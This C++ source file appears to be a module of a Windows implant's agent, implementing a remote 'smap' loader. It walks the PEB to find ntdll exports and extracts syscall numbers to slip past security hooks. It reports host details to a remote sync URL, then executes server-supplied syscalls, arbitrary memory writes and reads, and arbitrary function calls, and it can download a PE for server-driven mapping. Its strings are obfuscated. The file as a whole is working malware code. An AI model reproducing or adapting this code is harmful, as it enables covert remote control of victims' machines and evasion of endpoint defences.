#include "agent.h"

#include <intrin.h>
#include <cstring>
#include <string>
#include <vector>

#ifndef SMAP_MAX_ARGS
#define SMAP_MAX_ARGS 16
#endif

static uint32_t smap_fnv1a32(const char* s) {
    uint32_t h = 2166136261u;
    for (; *s; ++s) {
        h ^= (uint8_t)*s;
        h *= 16777619u;
    }
    return h;
}

static uint16_t rd16(const uint8_t* p) { return (uint16_t)(p[0] | (p[1] << 8)); }
static uint32_t rd32(const uint8_t* p) {
    return (uint32_t)p[0] | ((uint32_t)p[1] << 8) | ((uint32_t)p[2] << 16) | ((uint32_t)p[3] << 24);
}
static uint64_t rd64(const uint8_t* p) {
    return (uint64_t)rd32(p) | ((uint64_t)rd32(p + 4) << 32);
}
static void put16(std::vector<uint8_t>& b, uint16_t v) {
    b.push_back((uint8_t)v);
    b.push_back((uint8_t)(v >> 8));
}
static void put32(std::vector<uint8_t>& b, uint32_t v) {
    b.push_back((uint8_t)v);
    b.push_back((uint8_t)(v >> 8));
    b.push_back((uint8_t)(v >> 16));
    b.push_back((uint8_t)(v >> 24));
}
static void put64(std::vector<uint8_t>& b, uint64_t v) {
    put32(b, (uint32_t)v);
    put32(b, (uint32_t)(v >> 32));
}

static uint64_t g_main_tid = 0;
static void* g_term_thread = nullptr;
static void* g_sys_fn[1024] = {};

static uint32_t smap_swallow_exit(uint64_t a = 0, uint64_t b = 0, uint64_t c = 0, uint64_t d = 0) {
    (void)a; (void)b; (void)c; (void)d;
    if (g_term_thread && __readgsqword(0x48) != g_main_tid) {
        ((long (*)(void*, unsigned int))g_term_thread)((void*)(intptr_t)-2, 0);
    }
    return 0;
}

typedef struct _UNICODE_STRING_SMAP {
    USHORT Length;
    USHORT MaximumLength;
    PWSTR Buffer;
} UNICODE_STRING_SMAP;
typedef struct _PEB_LDR_DATA_SMAP {
    ULONG Length;
    BOOLEAN Initialized;
    UCHAR Pad[3];
    PVOID SsHandle;
    LIST_ENTRY InLoadOrderModuleList;
} PEB_LDR_DATA_SMAP;
typedef struct _LDR_DATA_TABLE_ENTRY_SMAP {
    LIST_ENTRY InLoadOrderLinks;
    LIST_ENTRY InMemoryOrderLinks;
    LIST_ENTRY InInitializationOrderLinks;
    PVOID DllBase;
    PVOID EntryPoint;
    ULONG SizeOfImage;
    UNICODE_STRING_SMAP FullDllName;
    UNICODE_STRING_SMAP BaseDllName;
} LDR_DATA_TABLE_ENTRY_SMAP;
typedef struct _PEB_SMAP {
    UINT8 Pad[0x18];
    PEB_LDR_DATA_SMAP* Ldr;
} PEB_SMAP;

struct SmapMod {
    char name[64];
    uint64_t base;
    uint64_t size;
};

static SmapMod g_mods[512];
static int g_nmods = 0;

static void ascii_from_wide(const wchar_t* w, int nbytes, char* out, int cap) {
    int n = nbytes / 2;
    if (n >= cap) n = cap - 1;
    for (int i = 0; i < n; i++) {
        out[i] = (w[i] < 128) ? (char)w[i] : '?';
    }
    out[n] = 0;
}
static void to_lower(char* s) {
    for (; *s; ++s) {
        if (*s >= 'A' && *s <= 'Z') *s = (char)(*s - 'A' + 'a');
    }
}

static void collect_modules() {
    g_nmods = 0;
    auto* peb = (PEB_SMAP*)__readgsqword(0x60);
    if (!peb || !peb->Ldr) return;
    LIST_ENTRY* head = &peb->Ldr->InLoadOrderModuleList;
    for (LIST_ENTRY* e = head->Flink; e != head && g_nmods < 512; e = e->Flink) {
        auto* m = (LDR_DATA_TABLE_ENTRY_SMAP*)e;
        if (!m->DllBase || !m->BaseDllName.Buffer) continue;
        SmapMod& dst = g_mods[g_nmods];
        ascii_from_wide(m->BaseDllName.Buffer, m->BaseDllName.Length, dst.name, 64);
        to_lower(dst.name);
        dst.base = (uint64_t)(uintptr_t)m->DllBase;
        dst.size = m->SizeOfImage;
        g_nmods++;
    }
}

static const SmapMod* find_mod(const char* name) {
    char want[64];
    std::snprintf(want, sizeof(want), "%s", name);
    to_lower(want);
    for (int i = 0; i < g_nmods; i++) {
        if (std::strcmp(g_mods[i].name, want) == 0) return &g_mods[i];
    }
    return nullptr;
}

static uint64_t resolve_in_module(const SmapMod* mod, const char* fname) {
    auto dos = (IMAGE_DOS_HEADER*)(uintptr_t)mod->base;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return 0;
    auto nt = (IMAGE_NT_HEADERS64*)(mod->base + (uint32_t)dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) return 0;
    auto dd = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    if (!dd.VirtualAddress || !dd.Size) return 0;
    auto exp = (IMAGE_EXPORT_DIRECTORY*)(mod->base + dd.VirtualAddress);
    auto names = (uint32_t*)(mod->base + exp->AddressOfNames);
    auto ords = (uint16_t*)(mod->base + exp->AddressOfNameOrdinals);
    auto funcs = (uint32_t*)(mod->base + exp->AddressOfFunctions);
    for (uint32_t i = 0; i < exp->NumberOfNames; i++) {
        const char* n = (const char*)(mod->base + names[i]);
        if (std::strcmp(n, fname) == 0) return mod->base + funcs[ords[i]];
    }
    return 0;
}

static int extract_ssn_raw(const uint8_t* p) {
    if (p[0] == 0x4C && p[1] == 0x8B && p[2] == 0xD1 && p[3] == 0xB8) {
        uint32_t ssn;
        std::memcpy(&ssn, p + 4, 4);
        return (int)ssn;
    }
    for (int i = 0; i < 24; i++) {
        if (p[i] != 0xB8) continue;
        for (int j = i + 5; j < 40; j++) {
            if (p[j] == 0x0F && p[j + 1] == 0x05) {
                uint32_t ssn;
                std::memcpy(&ssn, p + i + 1, 4);
                return (int)ssn;
            }
        }
    }
    return -1;
}

static int extract_ssn(const uint8_t* p) {
    int s = extract_ssn_raw(p);
    if (s >= 0) return s;
    if (p[0] == 0xE9 || p[0] == 0xFF) {
        for (int d = 1; d < 16; d++) {
            int up = extract_ssn_raw(p + d * 32);
            if (up >= 0) return up - d;
            int dn = extract_ssn_raw(p - d * 32);
            if (dn >= 0) return dn + d;
        }
    }
    return -1;
}

static bool ssn_of(const char* name, uint16_t* out) {
    const SmapMod* ntdll = find_mod("ntdll.dll");
    if (!ntdll) return false;
    uint64_t addr = resolve_in_module(ntdll, name);
    if (!addr) return false;
    int ssn = extract_ssn((const uint8_t*)(uintptr_t)addr);
    if (ssn < 0 || ssn > 0xFFFF) return false;
    if (ssn < 1024) g_sys_fn[ssn] = (void*)(uintptr_t)addr;
    if (std::strcmp(name, "NtTerminateThread") == 0) g_term_thread = (void*)(uintptr_t)addr;
    *out = (uint16_t)ssn;
    return true;
}

extern "C" void smap_set_ssn(unsigned ssn);
extern "C" void smap_set_gate(void* gate);
extern "C" void smap_syscall(void);

static uint64_t dispatch_fn(void* fn, int argc, uint64_t* a) {
    if (!fn) return 0xC0000001ull;
    switch (argc) {
    case 0: return ((uint64_t (*)())fn)();
    case 1: return ((uint64_t (*)(uint64_t))fn)(a[0]);
    case 2: return ((uint64_t (*)(uint64_t, uint64_t))fn)(a[0], a[1]);
    case 3: return ((uint64_t (*)(uint64_t, uint64_t, uint64_t))fn)(a[0], a[1], a[2]);
    case 4: return ((uint64_t (*)(uint64_t, uint64_t, uint64_t, uint64_t))fn)(a[0], a[1], a[2], a[3]);
    case 5: return ((uint64_t (*)(uint64_t, uint64_t, uint64_t, uint64_t, uint64_t))fn)(a[0], a[1], a[2], a[3], a[4]);
    case 6: return ((uint64_t (*)(uint64_t, uint64_t, uint64_t, uint64_t, uint64_t, uint64_t))fn)(a[0], a[1], a[2], a[3], a[4], a[5]);
    case 7: return ((uint64_t (*)(uint64_t, uint64_t, uint64_t, uint64_t, uint64_t, uint64_t, uint64_t))fn)(a[0], a[1], a[2], a[3], a[4], a[5], a[6]);
    case 8: return ((uint64_t (*)(uint64_t, uint64_t, uint64_t, uint64_t, uint64_t, uint64_t, uint64_t, uint64_t))fn)(a[0], a[1], a[2], a[3], a[4], a[5], a[6], a[7]);
    case 9: return ((uint64_t (*)(uint64_t, uint64_t, uint64_t, uint64_t, uint64_t, uint64_t, uint64_t, uint64_t, uint64_t))fn)(a[0], a[1], a[2], a[3], a[4], a[5], a[6], a[7], a[8]);
    case 10: return ((uint64_t (*)(uint64_t, uint64_t, uint64_t, uint64_t, uint64_t, uint64_t, uint64_t, uint64_t, uint64_t, uint64_t))fn)(a[0], a[1], a[2], a[3], a[4], a[5], a[6], a[7], a[8], a[9]);
    case 11: return ((uint64_t (*)(uint64_t, uint64_t, uint64_t, uint64_t, uint64_t, uint64_t, uint64_t, uint64_t, uint64_t, uint64_t, uint64_t))fn)(a[0], a[1], a[2], a[3], a[4], a[5], a[6], a[7], a[8], a[9], a[10]);
    default: return 0xC0000001ull;
    }
}

static uint64_t dispatch_ssn(uint16_t ssn, int argc, uint64_t* a) {
    void* fn = (ssn < 1024) ? g_sys_fn[ssn] : nullptr;
    if (fn) {
        return dispatch_fn(fn, argc, a);
    }
    smap_set_ssn(ssn);
    smap_set_gate(nullptr);
    return dispatch_fn(reinterpret_cast<void*>(smap_syscall), argc, a);
}

static bool parse_args(const uint8_t* p, size_t n, size_t off, int argc,
                       uint64_t* args, uint64_t* slots, int* ninout) {
    *ninout = 0;
    for (int i = 0; i < argc; i++) {
        if (off + 9 > n) return false;
        uint8_t kind = p[off];
        uint64_t imm = rd64(p + off + 1);
        off += 9;
        if (kind == 0) {
            args[i] = imm;
        } else if (kind == 1) {
            slots[*ninout] = imm;
            args[i] = (uint64_t)(uintptr_t)&slots[*ninout];
            (*ninout)++;
        } else {
            return false;
        }
    }
    return true;
}

static void build_result(uint32_t id, uint32_t status, uint64_t retval,
                         const uint64_t* inout, int ninout,
                         const uint8_t* blob, uint32_t blob_len, std::vector<uint8_t>& out) {
    out.clear();
    put32(out, id);
    put32(out, status);
    put64(out, retval);
    put16(out, (uint16_t)ninout);
    for (int i = 0; i < ninout; i++) put64(out, inout[i]);
    put32(out, blob_len);
    if (blob_len) out.insert(out.end(), blob, blob + blob_len);
}

static bool parse_frame(const std::string& resp, uint8_t* typ, std::vector<uint8_t>& payload) {
    if (resp.size() < 5) return false;
    auto* p = reinterpret_cast<const uint8_t*>(resp.data());
    uint32_t n = rd32(p);
    if (n < 1 || n > (8u << 20) || 4 + n > resp.size()) return false;
    *typ = p[4];
    payload.assign(p + 5, p + 4 + n);
    return true;
}

static bool smap_post(const AgentConfig& cfg, const std::string& job_id, char kind,
                      const uint8_t* payload, uint32_t n, std::string& resp) {
    StrOut hdr;
    hdr << "M " << cfg.agent_id << ' ' << job_id << ' ' << kind << '\n';
    std::string body = hdr.str();
    if (n) body.append(reinterpret_cast<const char*>(payload), n);
    const std::wstring raw = OBFSW(L"application/octet-stream");
    return http_post_raw(cfg.sync_url, raw.c_str(), body, resp);
}

static std::vector<uint8_t> build_hello() {
    collect_modules();
    std::memset(g_sys_fn, 0, sizeof(g_sys_fn));
    g_term_thread = nullptr;
    static const char* kNt[] = {
        "NtAllocateVirtualMemory",
        "NtProtectVirtualMemory",
        "NtFreeVirtualMemory",
        "NtCreateSection",
        "NtMapViewOfSection",
        "NtClose",
        "NtCreateFile",
        "NtWriteFile",
        "NtCreateThreadEx",
        "NtWaitForSingleObject",
        "NtTerminateThread",
    };
    struct Pair { uint32_t hash; uint16_t ssn; } ssns[16];
    int nssn = 0;
    for (const char* name : kNt) {
        uint16_t ssn = 0;
        if (!ssn_of(name, &ssn)) continue;
        ssns[nssn++] = {smap_fnv1a32(name), ssn};
    }
    const uint8_t* kusd = (const uint8_t*)(uintptr_t)0x7FFE0000ull;
    uint32_t build = *(const uint16_t*)(kusd + 0x260);
    uint32_t major = *(const uint32_t*)(kusd + 0x26C);
    uint32_t minor = *(const uint32_t*)(kusd + 0x270);
    uint8_t* peb = (uint8_t*)__readgsqword(0x60);
    uint8_t* pp = peb ? *(uint8_t**)(peb + 0x20) : nullptr;
    char path[300]{};
    if (pp) {
        auto* image = (UNICODE_STRING_SMAP*)(pp + 0x60);
        if (image->Buffer && image->Length) {
            ascii_from_wide(image->Buffer, image->Length, path, sizeof(path));
        }
    }
    std::vector<uint8_t> p;
    put32(p, 0x3150414D);
    put16(p, 1);
    put16(p, 2);
    put32(p, build);
    put32(p, major);
    put32(p, minor);
    put64(p, (uint64_t)(uintptr_t)&smap_swallow_exit);
    put16(p, (uint16_t)nssn);
    for (int i = 0; i < nssn; i++) {
        put32(p, ssns[i].hash);
        put16(p, ssns[i].ssn);
    }
    put16(p, (uint16_t)g_nmods);
    for (int i = 0; i < g_nmods; i++) {
        size_t nl = std::strlen(g_mods[i].name);
        if (nl > 255) nl = 255;
        p.push_back((uint8_t)nl);
        p.insert(p.end(), g_mods[i].name, g_mods[i].name + nl);
        put64(p, g_mods[i].base);
        put64(p, g_mods[i].size);
    }
    size_t pl = std::strlen(path);
    if (pl > 255) pl = 255;
    put16(p, (uint16_t)pl);
    p.insert(p.end(), path, path + pl);
    return p;
}

static bool handle_syscall(const uint8_t* p, size_t n, std::vector<uint8_t>& out) {
    if (n < 8) return false;
    uint32_t id = rd32(p);
    uint16_t ssn = rd16(p + 4);
    int argc = p[6];
    if (argc < 0 || argc > SMAP_MAX_ARGS) return false;
    uint64_t slots[8]{};
    uint64_t args[16]{};
    int ninout = 0;
    if (!parse_args(p, n, 8, argc, args, slots, &ninout)) {
        build_result(id, 0xC0000001u, 0, nullptr, 0, nullptr, 0, out);
        return true;
    }
    uint64_t ret = dispatch_ssn(ssn, argc, args);
    build_result(id, (uint32_t)ret, ret, slots, ninout, nullptr, 0, out);
    return true;
}

static bool handle_call(const uint8_t* p, size_t n, std::vector<uint8_t>& out) {
    if (n < 14) return false;
    uint32_t id = rd32(p);
    uint64_t entry = rd64(p + 4);
    int argc = p[12];
    if (argc < 0 || argc > SMAP_MAX_ARGS) return false;
    uint64_t slots[8]{};
    uint64_t args[16]{};
    int ninout = 0;
    if (!parse_args(p, n, 14, argc, args, slots, &ninout)) {
        build_result(id, 0xC0000001u, 0, nullptr, 0, nullptr, 0, out);
        return true;
    }
    uint64_t ret = dispatch_fn((void*)(uintptr_t)entry, argc, args);
    build_result(id, 0, ret, slots, ninout, nullptr, 0, out);
    return true;
}

static bool handle_memcpy(const uint8_t* p, size_t n, std::vector<uint8_t>& out) {
    if (n < 16) return false;
    uint32_t id = rd32(p);
    uint64_t dest = rd64(p + 4);
    uint32_t len = rd32(p + 12);
    if (n < 16u + len) return false;
    std::memcpy((void*)(uintptr_t)dest, p + 16, len);
    build_result(id, 0, 0, nullptr, 0, nullptr, 0, out);
    return true;
}

static bool handle_memread(const uint8_t* p, size_t n, std::vector<uint8_t>& out) {
    if (n < 16) return false;
    uint32_t id = rd32(p);
    uint64_t src = rd64(p + 4);
    uint32_t len = rd32(p + 12);
    if (len > (4u << 20)) return false;
    std::vector<uint8_t> blob(len);
    if (len) std::memcpy(blob.data(), (const void*)(uintptr_t)src, len);
    build_result(id, 0, 0, nullptr, 0, blob.data(), len, out);
    return true;
}

static std::string smap_err_json(const std::vector<uint8_t>& payload, const char* fallback) {
    std::string msg = fallback ? fallback : "smap";
    if (payload.size() >= 6) {
        uint16_t ml = rd16(payload.data() + 4);
        if (ml && 6u + ml <= payload.size()) {
            msg.assign(reinterpret_cast<const char*>(payload.data() + 6), ml);
        }
    }
    StrOut o;
    o << OBFS("{\"ok\":0,\"error\":\"") << json_escape(msg) << "\"}";
    return o.str();
}

std::string smap_run(const AgentConfig& cfg, const std::string& job_id, const std::string& url) {
    g_main_tid = __readgsqword(0x48);
    if (cfg.agent_id.empty() || job_id.empty() || cfg.sync_url.empty()) {
        return OBFS("{\"ok\":0,\"error\":\"smap\"}");
    }
    std::string resp;
    if (!url.empty()) {
        std::string pe;
        std::string derr;
        if (!agent_fetch_pe(url, pe, derr)) {
            StrOut o;
            o << OBFS("{\"ok\":0,\"error\":\"") << (derr.empty() ? OBFS("dl") : derr) << "\"}";
            return o.str();
        }
        if (!smap_post(cfg, job_id, 'p', reinterpret_cast<const uint8_t*>(pe.data()), (uint32_t)pe.size(), resp)) {
            return OBFS("{\"ok\":0,\"error\":\"peup\"}");
        }
        uint8_t t0 = 0;
        std::vector<uint8_t> p0;
        if (!parse_frame(resp, &t0, p0)) {
            return OBFS("{\"ok\":0,\"error\":\"frame\"}");
        }
        if (t0 == 16) {
            return smap_err_json(p0, "pe");
        }
        if (t0 != 17) {
            return OBFS("{\"ok\":0,\"error\":\"ack\"}");
        }
        pe.clear();
        pe.shrink_to_fit();
    }
    auto hello = build_hello();
    if (!smap_post(cfg, job_id, 'h', hello.data(), (uint32_t)hello.size(), resp)) {
        return OBFS("{\"ok\":0,\"error\":\"hello\"}");
    }
    std::string base = "0";
    for (int step = 0; step < 4000; ++step) {
        agent_heartbeat_tick();
        uint8_t typ = 0;
        std::vector<uint8_t> payload;
        if (!parse_frame(resp, &typ, payload)) {
            return OBFS("{\"ok\":0,\"error\":\"frame\"}");
        }
        if (typ == 15) {
            StrOut o;
            o << OBFS("{\"ok\":1,\"op\":\"smap\",\"base\":\"") << base << "\"}";
            return o.str();
        }
        if (typ == 16) {
            return smap_err_json(payload, "smap");
        }
        std::vector<uint8_t> result;
        bool ok = false;
        if (typ == 10) ok = handle_syscall(payload.data(), payload.size(), result);
        else if (typ == 11) {
            if (payload.size() >= 16) {
                char tmp[32];
                std::snprintf(tmp, sizeof(tmp), "0x%llx", (unsigned long long)rd64(payload.data() + 4));
                if (base == "0") base = tmp;
            }
            ok = handle_memcpy(payload.data(), payload.size(), result);
        }
        else if (typ == 12) ok = handle_memread(payload.data(), payload.size(), result);
        else if (typ == 14) ok = handle_call(payload.data(), payload.size(), result);
        else return OBFS("{\"ok\":0,\"error\":\"type\"}");
        if (!ok || !smap_post(cfg, job_id, 'r', result.data(), (uint32_t)result.size(), resp)) {
            return OBFS("{\"ok\":0,\"error\":\"io\"}");
        }
    }
    return OBFS("{\"ok\":0,\"error\":\"loop\"}");
}
